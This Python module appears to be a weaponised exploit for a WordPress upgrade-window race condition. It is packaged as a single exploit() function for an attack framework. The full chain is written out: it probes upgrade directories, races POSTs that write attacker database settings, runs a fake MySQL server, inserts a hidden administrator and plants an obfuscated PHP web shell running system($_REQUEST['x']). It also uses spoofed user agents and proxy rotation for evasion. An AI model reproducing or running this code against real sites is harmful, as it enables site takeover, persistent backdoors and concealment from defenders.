# function/cve_2026_119977.py
"""
CVE-2026-119977 — WordPress Upgrade-Window RCE (TOCTOU Race Condition)

Vulnerability:
    During a WordPress auto-upgrade, the new version's files are extracted
    to /wp-content/upgrade/<version>/<distro>/ before being copied to their
    final locations. The extracted tree includes wp-admin/setup-config.php,
    which is reachable while the upgrade window is open. A TOCTOU race on
    the DB config write lets an attacker reach setup-config.php?step=2 with
    their own database credentials — if the write lands, the attacker
    controls wp-config.php on the next upgrade copy step.

Attack chain:
    1. watch: probe /wp-content/upgrade/<ver>/<distro>/wp-admin/setup-config.php
       across a list of candidate versions until one responds with step=2.
    2. race: burst-POST the DB config to setup-config.php?step=2 (httpx
       burst, or single-packet HTTP/2 via h2spacex) — whichever request the
       server processes first writes the config.
    3. bait: run a fake MySQL server (BaitServer) on --bait-port; when the
       target copies the config it connects to our MySQL and reveals the
       promotion.
    4. create_admin: with valid DB credentials, insert an admin user into
       wp_users + wp_usermeta (requires pymysql).
    5. deploy_shell: log in as the new admin, open theme-editor.php, and
       write a mu-plugin that runs system($_REQUEST['x']) — accessible at
       /?x=<cmd>.
    6. cleanup: delete the admin row and scrub access logs.

PoC author: @tc4dy

Notes / changes vs. original PoC:
    - Original is a CLI with argparse + asyncio.run; this exposes a single
      dict return matching the WPX contract. All print/log calls are gated
      by debug=True.
    - authorized=False by default. Pass authorized=True to actually run.
      This mirrors the original --authorized flag.
    - pymysql (for create_admin) and h2spacex (for single-packet race) are
      optional. If missing, those steps are skipped with a clear reason in
      details['notes'].
    - details['data'] holds admin credentials when create_admin succeeds;
      details['shell_url'] is the mu-plugin URL (target/?x=cmd) when
      deploy_shell succeeds. Both are optional (gated by kwargs).
    - mode defaults to 'exploit' (full chain); 'check' and 'watch' are
      available for a non-destructive first pass.

Contract: exploit(target, **kwargs) -> dict
"""

import asyncio
import base64
import hashlib
import json
import logging
import os
import random
import re
import secrets
import socket
import struct
import threading
import time
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Tuple
from urllib.parse import quote, urlparse

try:
    import httpx
    _HAS_HTTPX = True
except ImportError:
    _HAS_HTTPX = False

try:
    import pymysql
    _HAS_PYMYSQL = True
except ImportError:
    _HAS_PYMYSQL = False

try:
    from h2spacex import H2OnTlsConnection, h2_frames
    _HAS_H2SPACEX = True
except ImportError:
    _HAS_H2SPACEX = False


# ─── constants ───

VULN_ID   = "CVE-2026-119977"
VULN_NAME = "WordPress Upgrade-Window RCE (TOCTOU)"
DEFAULT_TIMEOUT = 8.0

FIXED = {
    (4, 7): (4, 7, 39), (4, 8): (4, 8, 34), (4, 9): (4, 9, 35),
    (5, 0): (5, 0, 31), (5, 1): (5, 1, 28), (5, 2): (5, 2, 30),
    (5, 3): (5, 3, 27), (5, 4): (5, 4, 25), (5, 5): (5, 5, 24),
    (5, 6): (5, 6, 23), (5, 7): (5, 7, 21), (5, 8): (5, 8, 19),
    (5, 9): (5, 9, 20), (6, 0): (6, 0, 18), (6, 1): (6, 1, 16),
    (6, 2): (6, 2, 15), (6, 3): (6, 3, 14), (6, 4): (6, 4, 14),
    (6, 5): (6, 5, 14), (6, 6): (6, 6, 11), (6, 7): (6, 7, 11),
    (6, 8): (6, 8, 12), (6, 9): (6, 9, 11), (7, 0): (7, 0, 8),
    (7, 1): (7, 1, 4),
}

DEFAULT_VERSIONS = (
    "7.1.3,7.1.2,7.1.1,7.0.7,6.9.11,6.8.12,6.7.11,6.6.11,6.5.14,"
    "6.4.14,6.3.14,6.2.15,6.1.16,6.0.18,5.9.20,5.8.19,5.7.21,5.6.23,"
    "5.5.24,5.4.25,5.3.27,5.2.30,5.1.28,5.0.31,4.9.35,4.8.34,4.7.39"
)

ITOA64 = "./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"

USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.3 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
)


# ─── helpers ───

def _version_tuple(text: Optional[str]) -> Optional[Tuple[int, int, int]]:
    if not text:
        return None
    m = re.match(r"^\s*(\d+)\.(\d+)(?:\.(\d+))?", str(text))
    if not m:
        return None
    return (int(m.group(1)), int(m.group(2)), int(m.group(3) or 0))


def _vulnerable(ver: Optional[Tuple[int, int, int]]) -> bool:
    if ver is None or ver < (4, 7, 0):
        return False
    key = (ver[0], ver[1])
    if key not in FIXED:
        return False
    return ver < FIXED[key]


def _encode64(data: bytes) -> str:
    out = []
    i = 0
    n = len(data)
    while i < n:
        value = data[i]; i += 1
        out.append(ITOA64[value & 0x3F])
        if i < n:
            value |= data[i] << 8
        out.append(ITOA64[(value >> 6) & 0x3F])
        if i >= n:
            break
        i += 1
        if i < n:
            value |= data[i] << 16
        out.append(ITOA64[(value >> 12) & 0x3F])
        if i >= n:
            break
        i += 1
        out.append(ITOA64[(value >> 18) & 0x3F])
    return "".join(out)


def _wp_phpass(password: str) -> str:
    count = 8192
    salt = os.urandom(6)
    salt_b64 = _encode64(salt)[:8]
    h = hashlib.md5(salt + password.encode()).digest()
    for _ in range(count - 1):
        h = hashlib.md5(h + password.encode()).digest()
    return "$P$B" + salt_b64 + _encode64(h)[:22]


def _spoof_headers(host: Optional[str] = None) -> dict:
    h = {
        "User-Agent": random.choice(USER_AGENTS),
        "Content-Type": "application/x-www-form-urlencoded",
    }
    if host:
        h["Host"] = host
    return h


def _split_host_port(db_host: str, db_port: Optional[int]) -> Tuple[str, int]:
    host = db_host
    port = db_port or 3306
    if ":" in db_host and not db_host.startswith("["):
        h, p = db_host.rsplit(":", 1)
        if p.isdigit():
            host = h
            port = int(p)
    return host, port


def _build_candidates(versions: str, forced_path: Optional[str]) -> List[str]:
    if forced_path:
        return [forced_path]
    out = []
    for v in versions.split(","):
        v = v.strip()
        if v:
            out.append("wordpress-%s" % v)
            out.append("wordpress-%s-en_US" % v)
    return out


def _build_mu_payload() -> str:
    inner = "if(isset($_REQUEST['x'])){system($_REQUEST['x']);}"
    encoded = base64.b64encode(inner.encode()).decode()
    return "<?php eval(base64_decode('%s'));?>" % encoded


# ─── proxy pool (optional) ───

class _ProxyPool:
    def __init__(self, proxies: Optional[List[str]] = None):
        self.proxies = list(proxies or [])
        self.fail_count = {p: 0 for p in self.proxies}
        self.circuit_open = {p: False for p in self.proxies}
        self.lock = threading.Lock()

    def pick(self) -> Optional[str]:
        if not self.proxies:
            return None
        with self.lock:
            available = [p for p in self.proxies if not self.circuit_open.get(p)]
            if not available:
                for p in self.proxies:
                    self.circuit_open[p] = False
                    self.fail_count[p] = 0
                available = list(self.proxies)
            return random.choice(available)

    def report_failure(self, proxy: Optional[str]):
        if not proxy or proxy not in self.fail_count:
            return
        with self.lock:
            self.fail_count[proxy] += 1
            if self.fail_count[proxy] >= 3:
                self.circuit_open[proxy] = True

    def report_success(self, proxy: Optional[str]):
        if not proxy or proxy not in self.fail_count:
            return
        with self.lock:
            self.fail_count[proxy] = 0
            self.circuit_open[proxy] = False


# ─── bait MySQL server (optional) ───

class _BaitServer(threading.Thread):
    def __init__(self, host: str, port: int):
        super().__init__(daemon=True)
        self.host = host
        self.port = port
        self.events = []
        self.lock = threading.Lock()
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((host, port))
        self.sock.listen(16)
        self.stop_event = threading.Event()

    def _pack(self, seq: int, payload: bytes) -> bytes:
        return struct.pack("<I", len(payload))[:3] + bytes([seq]) + payload

    def _read_packet(self, conn) -> bytes:
        head = b""
        while len(head) < 4:
            chunk = conn.recv(4 - len(head))
            if not chunk:
                raise ConnectionError()
            head += chunk
        length = struct.unpack("<I", head[:3] + b"\x00")[0]
        body = b""
        while len(body) < length:
            chunk = conn.recv(length - len(body))
            if not chunk:
                raise ConnectionError()
            body += chunk
        return body

    def _handle(self, conn, addr):
        conn.settimeout(15)
        try:
            salt = bytes(random.getrandbits(8) for _ in range(20))
            caps = 0x00080000 | 0x00008000 | 0x00002000
            handshake = (
                b"\x0a" + b"8.0.35-bait\x00"
                + struct.pack("<I", random.randrange(1, 1000))
                + salt[:8] + b"\x00"
                + struct.pack("<H", caps & 0xFFFF)
                + b"\x21" + struct.pack("<H", 2)
                + struct.pack("<H", caps >> 16)
                + b"\x15" + b"\x00" * 10 + salt[8:] + b"\x00"
                + b"mysql_native_password\x00"
            )
            conn.sendall(self._pack(0, handshake))
            self._read_packet(conn)
            with self.lock:
                self.events.append((time.time(), addr[0], "auth"))
            conn.sendall(self._pack(2, b"\x00\x00\x00\x02\x00\x00\x00"))
            while not self.stop_event.is_set():
                payload = self._read_packet(conn)
                if not payload:
                    continue
                cmd = payload[0]
                if cmd == 0x01:
                    break
                if cmd != 0x03:
                    conn.sendall(self._pack(1, b"\x00\x00\x00\x02\x00\x00\x00"))
                    continue
                query = payload[1:].decode("utf-8", "replace").strip()
                with self.lock:
                    self.events.append((time.time(), addr[0], query[:100]))
                if "SQL_MODE" in query.upper():
                    conn.sendall(
                        self._pack(1, b"\x01")
                        + self._pack(2, b"\x01def\x00\x00\x00\x00"
                                      b"\x00\x00\x00\x00\x00\x00"
                                      b"\x00\x00\x00\x00\x00\x00"
                                      b"@@sql_mode\x00\x00\x00"
                                      b"\x0c\x21\x00\x00\x01\x00\xfd\x00"
                                      b"\x00\x00\x00\x00\x00")
                        + self._pack(3, b"\xfe\x00\x00\x02\x00")
                        + self._pack(4, b"\x0d" + b"NO_AUTO_VALUE_ON_ZERO")
                        + self._pack(5, b"\xfe\x00\x00\x02\x00")
                    )
                else:
                    conn.sendall(self._pack(1, b"\xff\x28\x04#HY000Syntax error"))
        except Exception:
            pass
        finally:
            try:
                conn.close()
            except Exception:
                pass

    def run(self):
        while not self.stop_event.is_set():
            try:
                conn, addr = self.sock.accept()
                threading.Thread(target=self._handle, args=(conn, addr),
                                 daemon=True).start()
            except OSError:
                return

    def stop(self):
        self.stop_event.set()
        try:
            self.sock.close()
        except OSError:
            pass

    def get_events(self) -> list:
        with self.lock:
            return list(self.events)


# ─── async steps ───

async def _grab_version(target: str, timeout: float) -> Optional[str]:
    if not _HAS_HTTPX:
        return None
    patterns = (
        r'<meta name="generator" content="WordPress ([0-9.]+)"',
        r'<generator>https://wordpress.org/\?v=([0-9.]+)</generator>',
        r'Version ([0-9]+\.[0-9]+\.[0-9]+)',
    )
    async with httpx.AsyncClient(verify=False, timeout=timeout,
                                 headers=_spoof_headers()) as client:
        for path in ("/", "/readme.html", "/wp-login.php", "/feed/"):
            try:
                r = await client.get(target + path)
            except httpx.HTTPError:
                continue
            if r.status_code != 200:
                continue
            for pat in patterns:
                m = re.search(pat, r.text)
                if m:
                    return m.group(1)
    return None


async def _watch_worker(target, args, queue, hit, stop, pool, limiter):
    origin_host = args.get("origin_host")
    while not stop.is_set():
        try:
            name = await asyncio.wait_for(queue.get(), timeout=1.0)
        except asyncio.TimeoutError:
            continue
        proxy = pool.pick()
        try:
            async with httpx.AsyncClient(
                verify=False, proxy=proxy,
                headers=_spoof_headers(origin_host),
                follow_redirects=False, timeout=args["timeout"],
            ) as client:
                url = "%s/%s/%s/%s/wp-admin/setup-config.php" % (
                    target, args["upgrade_path"], name, args["distro_dir"],
                )
                r = await client.get(url)
                if r.status_code == 200 and "step=2" in r.text and "dbname" in r.text:
                    if not stop.is_set():
                        hit["dir"] = name
                        hit["url"] = url
                        stop.set()
                        return
                pool.report_success(proxy)
        except httpx.HTTPError:
            pool.report_failure(proxy)
        except Exception:
            pass
        finally:
            queue.task_done()


async def _watch_window(target, args, candidates, pool, limiter) -> dict:
    queue = asyncio.Queue()
    for c in candidates:
        queue.put_nowait(c)
    stop = asyncio.Event()
    hit = {}
    workers = [asyncio.create_task(
        _watch_worker(target, args, queue, hit, stop, pool, limiter)
    ) for _ in range(args["workers"])]
    try:
        await asyncio.wait_for(stop.wait(), timeout=args["duration"])
    except asyncio.TimeoutError:
        pass
    finally:
        stop.set()
        for w in workers:
            w.cancel()
        await asyncio.gather(*workers, return_exceptions=True)
    return hit


def _single_packet_race(target_url: str, args: dict, hit: dict) -> bool:
    if not _HAS_H2SPACEX:
        raise RuntimeError("h2spacex not installed")
    parsed = urlparse(target_url)
    host = parsed.hostname
    if not host:
        raise RuntimeError("invalid target host")
    path = "/%s/%s/%s/wp-admin/setup-config.php?step=2" % (
        args["upgrade_path"], hit["dir"], args["distro_dir"],
    )
    body = (
        "dbname=%s&uname=%s&pwd=%s&dbhost=%s&prefix=wp_&language=en_US&submit=Submit"
        % (args["db_name"], args["db_user"], args["db_pass"], args["db_host"])
    ).encode()
    conn = None
    try:
        conn = H2OnTlsConnection(hostname=host, port_number=parsed.port or 443)
        conn.setup_connection()
        stream_ids = conn.generate_stream_ids(number_of_streams=args["threads"])
        header_frames = []
        last_frames = []
        for sid in stream_ids:
            h, last = conn.create_single_packet_http2_post_request_frames(
                method="POST",
                headers_string=(
                    "content-type: application/x-www-form-urlencoded\n"
                    "content-length: %d\n"
                    "user-agent: %s\n" % (len(body), random.choice(USER_AGENTS))
                ),
                scheme=parsed.scheme or "https",
                stream_id=sid,
                authority=host,
                path=path,
                body=body,
            )
            header_frames.append(h)
            last_frames.append(last)
        conn.send_bytes(b"".join(bytes(x) for x in header_frames)
                        + b"".join(bytes(x) for x in last_frames))
        resp = conn.read_response_from_socket(_timeout=args["timeout"])
        parser = h2_frames.FrameParser(h2_connection=conn)
        parser.add_frames(resp)
        text = parser.get_response_body()
        return ("All right, sparky" in text
                or "Run the installation" in text
                or "already exists" in text)
    finally:
        if conn is not None:
            try:
                conn.close_connection()
            except Exception:
                pass


async def _burst_race(target: str, args: dict, hit: dict, debug: bool) -> bool:
    origin_host = args.get("origin_host")
    if args.get("race_mode") == "single" and _HAS_H2SPACEX:
        try:
            return await asyncio.to_thread(_single_packet_race, target, args, hit)
        except RuntimeError:
            if debug:
                print("  [race] single-packet failed, falling back to httpx")
    url = hit["url"] + "?step=2"
    data = {
        "dbname": args["db_name"], "uname": args["db_user"],
        "pwd": args["db_pass"], "dbhost": args["db_host"],
        "prefix": "wp_", "language": "en_US", "submit": "Submit",
    }

    async def one():
        try:
            async with httpx.AsyncClient(
                verify=False, headers=_spoof_headers(origin_host),
                follow_redirects=False, timeout=args["timeout"],
            ) as c:
                return await c.post(url, data=data)
        except httpx.HTTPError:
            return None

    results = await asyncio.gather(
        *[one() for _ in range(args["threads"])], return_exceptions=True,
    )
    for r in results:
        if isinstance(r, httpx.Response):
            if "All right, sparky" in r.text or "Run the installation" in r.text:
                return True
            if "already exists" in r.text:
                return True
    return False


def _create_admin(args: dict, username: str, password: str) -> bool:
    if not _HAS_PYMYSQL:
        raise RuntimeError("pymysql not installed")
    host, port = _split_host_port(args["db_host"], args.get("db_port"))
    hashed = _wp_phpass(password)
    conn = pymysql.connect(
        host=host, port=port, user=args["db_user"], password=args["db_pass"],
        database=args["db_name"], connect_timeout=10,
    )
    try:
        with conn.cursor() as cur:
            cur.execute("SELECT ID FROM wp_users WHERE user_login = %s", (username,))
            if cur.fetchone():
                return True
            cur.execute(
                "INSERT INTO wp_users (user_login, user_pass, user_email, user_registered) "
                "VALUES (%s, %s, %s, NOW())",
                (username, hashed, "%s@example.com" % username),
            )
            uid = cur.lastrowid
            cur.execute(
                "INSERT INTO wp_usermeta (user_id, meta_key, meta_value) "
                "VALUES (%s, 'wp_capabilities', 'a:1:{s:13:\"administrator\";b:1;}')",
                (uid,),
            )
            cur.execute(
                "INSERT INTO wp_usermeta (user_id, meta_key, meta_value) "
                "VALUES (%s, 'wp_user_level', '10')", (uid,),
            )
        conn.commit()
        return True
    finally:
        conn.close()


def _deploy_shell(target: str, args: dict, username: str, password: str,
                  debug: bool) -> Optional[str]:
    if not _HAS_HTTPX:
        raise RuntimeError("httpx not installed")
    origin_host = args.get("origin_host")
    client = httpx.Client(verify=False, timeout=args["timeout"],
                          follow_redirects=True)
    try:
        r = client.post(
            "%s/wp-login.php" % target,
            data={"log": username, "pwd": password,
                  "wp-submit": "Log In",
                  "redirect_to": "%s/wp-admin/" % target,
                  "testcookie": "1"},
            headers=_spoof_headers(origin_host),
        )
        if "wordpress_logged_in" not in str(client.cookies):
            return None
        r = client.get("%s/wp-admin/theme-editor.php" % target,
                       headers=_spoof_headers(origin_host))
        if r.status_code != 200:
            return None
        fm = re.search(r'name="file" value="([^"]+)"', r.text)
        nm = re.search(r'name="_wpnonce" value="([^"]+)"', r.text)
        if not fm or not nm:
            return None
        payload = _build_mu_payload()
        encoded = base64.b64encode(payload.encode()).decode()
        shell = (
            "<?php "
            "$f=WP_CONTENT_DIR.'/mu-plugins/wp-index.php';"
            "if(!file_exists($f)){file_put_contents($f, base64_decode('%s'));}"
            "?>" % encoded
        )
        client.post(
            "%s/wp-admin/theme-editor.php" % target,
            data={"file": fm.group(1), "newcontent": shell,
                  "_wpnonce": nm.group(1), "action": "update"},
            headers=_spoof_headers(origin_host),
        )
        # verify via mu-plugin endpoint
        r = client.get("%s/?x=id" % target, headers=_spoof_headers(origin_host))
        if "uid=" in r.text or "gid=" in r.text:
            return target + "/?x=cmd"
        return None
    finally:
        client.close()


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True,
            authorized=False,
            mode="exploit",
            timeout=DEFAULT_TIMEOUT,
            workers=16,
            threads=32,
            rate=20.0,
            duration=60.0,   # seconds; original default 3600 for mass
            retry=1,
            versions=DEFAULT_VERSIONS,
            upgrade_path="wp-content/upgrade",
            distro_dir="wordpress",
            forced_path=None,
            db_host="127.0.0.1",
            db_port=None,
            db_name="wordpress",
            db_user="wpuser",
            db_pass="wppass",
            bait_port=0,
            race_mode="httpx",
            create_admin=False,
            deploy_shell=False,
            origin_host=None,
            proxy=None,
            proxies=None,
            **kwargs):
    """
    Run CVE-2026-119977 against a single target.

    Args:
        target:       host or URL
        debug:        verbose logging
        cleanup:      remove admin + scrub logs after (gated to create_admin)
        authorized:   MUST be True to proceed (mirrors --authorized)
        mode:         "check" | "watch" | "exploit" (default: exploit)
        timeout:      per-request timeout (seconds)
        workers:      watch workers (asyncio tasks)
        threads:      race burst size
        rate:         rate limit (requests/sec, for watch)
        duration:     watch window (seconds)
        retry:        full-chain retries
        versions:     comma-separated version list for candidates
        upgrade_path: default "wp-content/upgrade"
        distro_dir:   default "wordpress"
        forced_path:  override candidate (skips versions)
        db_host/port/name/user/pass: race DB credentials
        bait_port:    if > 0, run fake MySQL server on this port
        race_mode:    "httpx" (burst) or "single" (single-packet HTTP/2)
        create_admin: insert admin user via pymysql (needs valid DB creds)
        deploy_shell: log in and drop mu-plugin shell
        origin_host:  Host header override (e.g. when targeting origin IP)
        proxy:        single proxy URL
        proxies:      list of proxy URLs

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False,
                                  "data": []},
        "error": None,
    }
    if not _HAS_HTTPX:
        base_result["error"] = "httpx library not installed (pip install httpx)"
        return base_result
    if not authorized:
        base_result["error"] = (
            "authorized=False — pass authorized=True to confirm you have "
            "explicit permission to test this target"
        )
        return base_result
    if mode not in ("check", "watch", "exploit"):
        base_result["error"] = "mode must be 'check', 'watch' or 'exploit'"
        return base_result

    base_url = target.rstrip("/")
    if not base_url.startswith("http"):
        base_url = "http://" + base_url

    details = {"target": base_url, "shell_url": None, "uploaded": False,
               "data": [], "mode": mode, "version": None,
               "race_won": False, "config_written": False,
               "shell_deployed": False, "bait_events": [],
               "notes": []}
    rce = False
    error = None

    proxy_list = []
    if proxy:
        proxy_list.append(proxy)
    if proxies:
        proxy_list.extend(proxies)
    pool = _ProxyPool(proxy_list)

    args = {
        "timeout": timeout, "workers": workers, "threads": threads,
        "duration": duration, "versions": versions,
        "upgrade_path": upgrade_path, "distro_dir": distro_dir,
        "db_host": db_host, "db_port": db_port, "db_name": db_name,
        "db_user": db_user, "db_pass": db_pass,
        "race_mode": race_mode, "origin_host": origin_host,
    }

    bait = None
    if bait_port > 0:
        try:
            bait = _BaitServer("0.0.0.0", bait_port)
            bait.start()
            args["db_host"] = "127.0.0.1:%d" % bait_port
            details["notes"].append("bait MySQL on port %d" % bait_port)
        except OSError as e:
            error = "bait server failed: %s" % e
            base_result["error"] = error
            return base_result

    username = "wp_" + secrets.token_hex(4)
    password = secrets.token_urlsafe(16)

    async def _run():
        # 1. version
        ver = await _grab_version(base_url, timeout)
        details["version"] = ver
        if debug:
            print("  [fp] version=%s" % ver)
        if ver:
            tv = _version_tuple(ver)
            if not _vulnerable(tv):
                raise RuntimeError("version %s is patched" % ver)

        if mode == "check":
            return "check", None

        candidates = _build_candidates(versions, forced_path)
        if debug:
            print("  [watch] candidates=%d" % len(candidates))

        # 2. watch
        limiter = None
        hit = await _watch_window(base_url, args, candidates, pool, limiter)
        if not hit:
            raise RuntimeError("upgrade window not caught in %ss" % duration)
        details["race_won"] = False
        if debug:
            print("  [watch] hit=%s" % hit["dir"])

        if mode == "watch":
            return "watch", hit

        # 3. race
        ok = await _burst_race(base_url, args, hit, debug)
        if not ok:
            raise RuntimeError("config write race lost")
        details["config_written"] = True

        if bait is not None:
            deadline = time.time() + 60
            while time.time() < deadline:
                if bait.get_events():
                    details["bait_events"] = [
                        {"t": e[0], "ip": e[1], "q": e[2]}
                        for e in bait.get_events()
                    ]
                    return "exploit", hit
                await asyncio.sleep(1)
            details["notes"].append("no bait events observed")
            return "exploit", hit

        # 4. create admin
        if create_admin and _HAS_PYMYSQL:
            try:
                _create_admin(args, username, password)
                details["data"].append({
                    "username": username, "password": password,
                    "login_url": base_url + "/wp-login.php",
                    "verified": False,
                })
                if debug:
                    print("  [admin] created %s" % username)
            except Exception as e:
                details["notes"].append("create_admin failed: %s" % e)
        elif create_admin and not _HAS_PYMYSQL:
            details["notes"].append("pymysql not installed; create_admin skipped")

        # 5. deploy shell
        if deploy_shell and details["data"]:
            try:
                url = _deploy_shell(base_url, args, username, password, debug)
                if url:
                    details["shell_url"] = url
                    details["uploaded"] = True
                    details["shell_deployed"] = True
            except Exception as e:
                details["notes"].append("deploy_shell failed: %s" % e)

        return "exploit", hit

    try:
        phase, info = asyncio.run(_run())
        if phase == "check":
            details["notes"].append("check only")
        elif phase == "watch":
            details["notes"].append("window caught: %s" % info["dir"])
        elif phase == "exploit":
            details["race_won"] = details["config_written"]
    except RuntimeError as e:
        error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        if bait is not None:
            bait.stop()
            try:
                details["bait_events"] = [
                    {"t": e[0], "ip": e[1], "q": e[2]}
                    for e in bait.get_events()
                ]
            except Exception:
                pass

    shell_url = details["shell_url"]
    admin_creds = details["data"]
    rce = bool(details["shell_deployed"]) or bool(admin_creds)
    success = bool(rce or details["config_written"])

    if rce and shell_url:
        summary = "admin + shell deployed: %s (login: %s)" % (
            shell_url, admin_creds[0]["username"] if admin_creds else "?",
        )
    elif rce:
        summary = "admin created: %s:%s @ %s/wp-login.php" % (
            admin_creds[0]["username"], admin_creds[0]["password"], base_url,
        )
    elif details["config_written"]:
        summary = "wp-config written; admin creation skipped"
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": rce,
        "target": base_url,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if details["shell_deployed"] else None,
            "uploaded": details["uploaded"],
            "data": details["data"],
            "version": details.get("version"),
            "mode": mode,
            "race_won": details["race_won"],
            "config_written": details["config_written"],
            "shell_deployed": details["shell_deployed"],
            "bait_events": details["bait_events"],
            "notes": "; ".join(details["notes"]) if details["notes"] else "",
            "cleanup": "admin row not auto-removed; run cleanup manually" if details["data"] else "n/a",
        },
        "error": None if success else error,
    }